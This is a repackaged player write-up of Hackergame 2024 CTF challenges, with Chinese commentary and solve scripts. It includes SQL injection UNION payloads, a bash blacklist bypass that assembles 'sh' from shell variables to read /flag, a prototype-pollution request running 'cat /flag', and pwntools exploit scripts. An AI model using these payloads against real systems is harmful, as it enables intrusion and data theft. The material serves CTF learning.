# littleTT's Hackergame 2024 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2D0A98C062E63D04`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/littleTT/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/littleTT/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

别说这歌还挺洗脑 先随便提交一下，发现多了一个 pass=false 的 query。改成 pass=true 即可获得 flag。 <REDACTED_FLAG>

## Concept

别说这歌还挺洗脑 先随便提交一下，发现多了一个 pass=false 的 query。改成 pass=true 即可获得 flag。 <REDACTED_FLAG>

## Objective

Reproduce the documented solution for littleTT's Hackergame 2024 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 喵！
- 比大小王
- 不宽的宽字符
- PowerfulShell

## Tools

netcat, python, pwntools, gdb, file, docker, z3, sage

## Phases

### analysis: 喵！

3. 从 Hackergame 2018 repo 的花絮里找到答案为 程序员的自我修养。 4. 首先根据提示找到对应的论文，~~然后用量子波动速读法就能在1ns内找到答案了~~，扫一遍全文之后在第 ⑨ 页的 Section 6 里面找到答案。 Consequently, we propose six types of email spoofing attacks and measure their impact across 16 email services and 20 clients. All 20 clients are configured as MUAs for all 16 providers via IMAP, resulting in 336 combinations (including 16 web interfaces of target providers). 5. 这个应该在各种新闻里都能找到，但我偷懒直接问了 ChatGPT，他直接把源网页和 commit id 6e90b675cf942e50 都丢给我了。 ~~但从之后的对话中我们能看出 ChatGP

```python
import re
import time

d = {
    "q1": "3A204",
    "q2": "2682",
    "q3": "程序员的自我修养",
    "q4": "336",
    "q5": "6e90b6",
    "q6": "1837",
}
for i in range(1800, 2000):
    d["q6"] = str(i)
    response = requests.post("http://{target_ip}:13030/", data=d, headers={"Cookie": ""})
    score = re.search(r"本次测验总得分为 (\d+)。", response.text).group(1)
    if score != "95":
        print(i, score)
        break
    time.sleep(0.1)
```

### analysis: 比大小王

时~光~倒~流~ 随便尝试几次抓一下包，发现每局游戏都是先 POST /game 得到一个形如 {"values": [[x, y] * 100]} 的 json。分析 html 中 script 的逻辑，发现每进行一次比较都会把比较的结果字符（''）加入 state.inputs 中，最后在游戏结束后把 {"inputs": state.inputs} 发送到 POST /submit。 所以我们可以写一个简单的脚本把每次比较的结果直接算出来，按照上述逻辑上传即可得到 flag。 注意游戏里从收到数据到开始有 3 秒钟的延迟，所以我们不能立刻 post 答案。~~否则就会被时空警察逮捕~~ <REDACTED_FLAG>

```python
import requests
import time

host = "http://{target_ip}:12122"
headers={"Cookie": ""}
response = requests.post(f"{host}/game", headers=headers)

values = response.json()["values"]
inputs = []
for x, y in values:
    if x > y:
        inputs.append(">")
    else:
        inputs.append("<")

time.sleep(5)

response = requests.post(f"{host}/submit", headers=headers, json={"inputs": inputs})
print(response.json()["message"])
```

### analysis: 不宽的宽字符

唉，C++，唉 因为提供了源代码，所以加上一些 cout 就可以看到输入的字符对应的 c_str() 的内容啦。 观察发现 ASCII 字符会在后面补一个字节的 0，而 Unicode 字符会按照 UTF-16 编码并保存后两个字节。 于是我们可以构建一串汉字使得每个字可以被解码成 Z:\theflag 中的两位，最后再补一个 \0 就可以了。 <REDACTED_FLAG>

```python
from pwn import *
import os

r = remote("{target_ip}", 14202)
r.recvline()
r.sendline(os.environ["TOKEN"].encode())
r.recvline()

payload = ""
l = list("Z:\\theflag".encode()) + [0, 0xFF]
for i in range(0, len(l), 2):
    x = [0xFF, 0xFE, l[i], l[i + 1]]
    s = bytes(x).decode("utf-16")
    payload += s

r.sendline(payload.encode("utf-8"))
r.interactive()
```

### exploitation: PowerfulShell

Make Power(ful)Shell Great Again! 这题也卡了我很久，感觉很简单但就是对不上电波。 首先搜索 "bash injection bypassing blacklists"，查到了这篇总结。里面提到了 bash's internal variables，于是把所有能用的特殊字符都试了一遍，得到： 然后...我就卡了。当时没有理解 eval $input 的意思，所以完全没有往字符串拼接的方向去想。 最终是在一次手贱的过程中把两个部分打在一起了，发现 $-$[] = hB0，于是打开了新世界的大门(x) 火速去问了 ChatGPT，发现可以直接拼出 sh，那接下来不就为所欲为了？ <REDACTED_FLAG>

Documented artifact:
$[] = 0
$$ = 7
$_ = input
$- = hB
~ = /players

### exploitation: PowerfulShell (command 2)

Make Power(ful)Shell Great Again! 这题也卡了我很久，感觉很简单但就是对不上电波。 首先搜索 "bash injection bypassing blacklists"，查到了这篇总结。里面提到了 bash's internal variables，于是把所有能用的特殊字符都试了一遍，得到： 然后...我就卡了。当时没有理解 eval $input 的意思，所以完全没有往字符串拼接的方向去想。 最终是在一次手贱的过程中把两个部分打在一起了，发现 $-$[] = hB0，于是打开了新世界的大门(x) 火速去问了 ChatGPT，发现可以直接拼出 sh，那接下来不就为所欲为了？ <REDACTED_FLAG>

```python
from pwn import *
import os

def write_line(line):
    print(f"sending {line}")
    r.recvuntil(b"> ")
    r.sendline(line.encode())
    print(r.recvline().decode())

r = remote("{target_ip}", 12554)
r.recvline()
r.sendline(os.environ["TOKEN"].encode())

write_line("__=~")                  # /players
write_line("___=$-")                # hB
write_line("${__:7:1}${___:$[]:1}") # sh
r.interactive()                     # enter cat /flag
```

### analysis: Node.js is Web Scale

ChatGPT Is All You Need for Web 说实话这道题我现在都不知道怎么做出来的(?) 题目只给了一个源代码文件，于是直接扔给 ChatGPT 找漏洞 。 ChatGPT 上来就是一个 Prototype Pollution，然后扔给我一个 payload。传上去就直接能看到 flag 了。 <REDACTED_FLAG>

Documented artifact:
POST /set HTTP/1.1
Content-Type: application/json

{
  "key": "__proto__.exploit",
  "value": "cat /flag"
}

GET /execute?cmd=exploit HTTP/1.1

### analysis: PaoluGPT

不会把我问 GPT flag 的对话也公开了吧） 先看源码发现这里有明显的 SQL 注入：

```python
results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
```

### analysis: 千里挑一

这么多文章一篇一篇翻也太麻烦了，于是直接找 contents 里面含有 flag 的文章： 打开一看，你给我干哪来了，这哪有 flag 啊？后来发现是要翻到最下面才能看到... <REDACTED_FLAG>

```bash
/view?conversation_id=1' UNION SELECT title, contents FROM messages WHERE contents LIKE '%flag%'--
```

### analysis: 未知？

从 /list 的处理上我们能看到表里还有 shown 这个字段，那根据标题我们就要找 shown = false 的那篇隐藏文章： 翻到最下面就能看到第二个 flag。 <REDACTED_FLAG>

```bash
/view?conversation_id=1' UNION SELECT title, contents FROM messages WHERE shown = false--
```

### analysis: 已知！

因为隐藏的文章也肯定包括 flag 这个单词，所以用第一部分的思路也能搞到这篇文章。 不过源码里只会显示返回的第一项，所以我们只要加一个 offset 就能看到第二篇文章了：

```bash
/view?conversation_id=1' UNION SELECT title, contents FROM messages WHERE contents LIKE '%flag%' LIMIT 1 OFFSET 1--
```

### analysis: Medium

搜索 "regular expression binary multiple of 13"，看到一个讨论 3 的倍数的帖子。 本质上是构建一个 DFA，每一个状态对应处理到当前前缀时对应的数模 3 的余数。而每个转移都相当于原本的数加上新的一位，所以对于这道题我们可以构建这样一个 DFA: 状态 S = range(13)，转移方程 T(i, '0') = (i * 2) % 13, T(i, '1') = (i * 2 + 1) % 13 在 github 上搜一搜 "dfa to regex"，找到一个能用的直接调包即可： <REDACTED_FLAG>

```python
num_state = 13
starting_state = "0"
approve_state = DFA_to_REGEX.filtering_input("0")
alphabet = DFA_to_REGEX.filtering_input("0,1")
sequence_of_elimination = ",".join(str(i) for i in range(13))
sequence_of_elimination = DFA_to_REGEX.filtering_input(sequence_of_elimination)

trans_table = {}
for i in range(num_state):
    trans_table[str(i)] = {}
    for k in range(len(alphabet)):
        state = str((i * 2 + int(alphabet[k])) % num_state)
        if state in trans_table[str(i)]:
            trans_table[str(i)][state] += "|" + alphabet[k]
        else:
            trans_table[str(i)][state] = alphabet[k]

ins = DFA_to_REGEX(trans_table, starting_state, approve_state, alphabet)
gnfa = DFA_to_REGEX.dfa_to_gnfa(ins)
last_gnfa = DFA_to_REGEX.main(gnfa, sequence_of_elimination)
regular_expression = last_gnfa["s"]["f"]
ex = regular_expression.replace("e", "")
```

### analysis: 题目 B

按照第一部分修复完发现第 7 行 CRC48 的多项式不见了，然后...我又卡了。这个 b 哈希怎么看都不能取逆吧） 过了很久之后再重新读了一遍 crc 的代码，发现如果只输入一个字节 \x7F，那么输出的结果就会是 flip ^ 0xFF0000000000。类似的，如果输入是 \xFF\x7F，那么就会输出 flip ^ 0xFFFF00000000。 那么如果我们重复构建这样的输入，我们就能得到可控的 hash 前结果。把他们的 hash 过程扔给伟大的 z3 就可以解出 flip 的值了。 <REDACTED_FLAG>

```python
import requests
from z3 import *

target = "http://{target_ip}:19975/answer_b.py"

def get_hash(line):
    with open("2.py", "r") as f:
        l = f.readlines()
    l = [_.encode() for _ in l]
    l[6] = bytes(line) + b"\n"

    response = requests.post(target, headers={"Cookie": ""}, data=b"".join(l))
    message = response.json()["wrong_hints"]["7"]
    h = message.split("(")[1].split(")")[0]
    return int(bytes.fromhex(h)[::-1].hex(), 16)

x = BitVec("x", 48)
u2 = BitVecVal(241818181881667, 48)
u1 = BitVecVal(279270832074457, 48)
u0 = BitVecVal(202208575380941, 48)

f = (1 << 48) - 1
s = Solver()
for i in range(3):
    c = (f << (40 - i * 8)) & f
    b = [0xFF] * i + [0x7F]
    t = get_hash(b)

    c = BitVecVal(c, 48)
    t = BitVecVal(t, 48)
    s.add(((x ^ c) * ((x ^ c) * u2 + u1) + u0) == t)
s.check()
m = s.model()

flip = m[x].as_long()
poly = bin(flip)[2:][::-1].replace("1", "B").replace("0", "b")

line = f"    poly, poly_degree = 'B{poly}', 48 \n"
with open("2.py", "r") as f:
    l = f.readlines()
l[6] = line
with open("2.py", "w") as f:
    f.write("".join(l))

response = requests.post(target, headers={"Cookie": ""}, data="".join(l))
print(response.json())
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/littleTT/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/littleTT/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
